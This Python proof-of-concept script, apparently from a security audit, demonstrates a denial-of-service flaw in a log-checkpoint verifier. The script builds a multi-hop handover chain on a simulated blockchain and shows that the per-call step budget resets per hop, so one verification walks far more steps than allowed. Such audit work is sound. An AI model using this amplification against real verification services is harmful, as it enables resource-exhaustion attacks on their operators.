"""PoC-10 (HIGH): max_total_0x14_steps cold-walk budget is reset per hop in _verify_0x14_utxo_chain instead of shared cumulatively across predecessor_chain (65x DoS amplification, violating SPEC-05 §6)."""
from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import _helpers as H
import seallink_verifier as sv


def main() -> None:
    chain_d = H.make_chain(tip_height=750000)
    notary = H.register_actor(chain_d, "id/dos-notary", "dn-own", {"notary": H.kp("dn-notary")})

    # Build a 4-hop handover chain (L1 -> L2 -> L3 -> L4), each with 8 checkpoints (7 UTXO walk steps per hop).
    # Total cold-walk steps across all 4 hops = 4 * 7 = 28 steps, far exceeding budget max_total_0x14_steps = 10!
    # (At default max_total_0x14_steps=16384 and 64 predecessor hops + head = 65 hops -> 1,064,960 steps!)
    budget = 10
    hops = 4
    cps_per_hop = 8  # 7 steps per hop (each <= budget=10, but cumulative 28 >> 10!)

    logs: list[H.LogBuilder] = []
    pred_chain: list[dict[str, object]] = []
    h = 749100
    for hop_i in range(hops):
        if hop_i == 0:
            lb = H.LogBuilder(chain_d, notary, "notary", label=f"hop-{hop_i}", gen_height=h)
        else:
            prev_lb = logs[-1]
            prev_term_cp = prev_lb.cps[-1]
            prev_term_tx = prev_lb.txids[-1]
            lb = H.LogBuilder(
                chain_d, notary, "notary", label=f"hop-{hop_i}",
                predecessor_log_id=prev_lb.log_id,
                predecessor_terminal_denials_root=prev_term_cp["payload"]["denials_root"],
                genesis_seal_outpoint={"txid": prev_term_tx, "vout": 1},
                genesis_seal_policy=prev_term_cp["payload"]["handover_next_policy"],
            )
        for seq_i in range(1, cps_per_hop + 1):
            h += 1
            is_last_of_hop = (seq_i == cps_per_hop)
            is_handover = is_last_of_hop and (hop_i < hops - 1)
            lb.append_checkpoint(height=h, terminal=is_handover, handover=is_handover)
        logs.append(lb)

    # predecessor_chain ordered newest predecessor -> oldest predecessor: [L3_term, L2_term, L1_term]
    for prev_lb in reversed(logs[:-1]):
        pred_chain.append({"checkpoint": prev_lb.cps[-1], "checkpoint_txid": prev_lb.txids[-1]})

    head_cp = logs[-1].cps[-1]
    head_tx = logs[-1].txids[-1]

    # Instrument _verify_0x14_utxo_chain to count total UTXO hops performed across ONE verify_log_checkpoint call!
    verifier = H.make_verifier(max_total_0x14_steps=budget)
    orig_walk = verifier._verify_0x14_utxo_chain
    call_steps: list[int] = []

    def counting_walk(seq: int, prev_op, prev_cp_oid, gen_op, ch, ex_head=None):
        call_steps.append(seq - 1)
        return orig_walk(seq, prev_op, prev_cp_oid, gen_op, ch, ex_head=ex_head)

    verifier._verify_0x14_utxo_chain = counting_walk  # type: ignore[method-assign]

    res = verifier.verify_log_checkpoint(
        head_cp, head_tx, sv.ChainView(chain_d),
        predecessor_chain=pred_chain,
        journal=H.make_journal("poc10"),
    )
    total_steps = sum(call_steps)
    print(f"Configured max_total_0x14_steps={budget}; actual per-hop steps={call_steps}; cumulative={total_steps}")
    print("verify_log_checkpoint verdict:", res)
    assert total_steps == hops * (cps_per_hop - 1) == 28
    assert total_steps > budget
    assert res.verdict == "ADMIT", f"Expected budget bypass ADMIT, got {res}"
    print(f"POC-10 CONFIRMED: Single verify_log_checkpoint walked {total_steps} steps (> budget {budget}); scales to 65x16384 = 1,064,960 steps!")


if __name__ == "__main__":
    main()
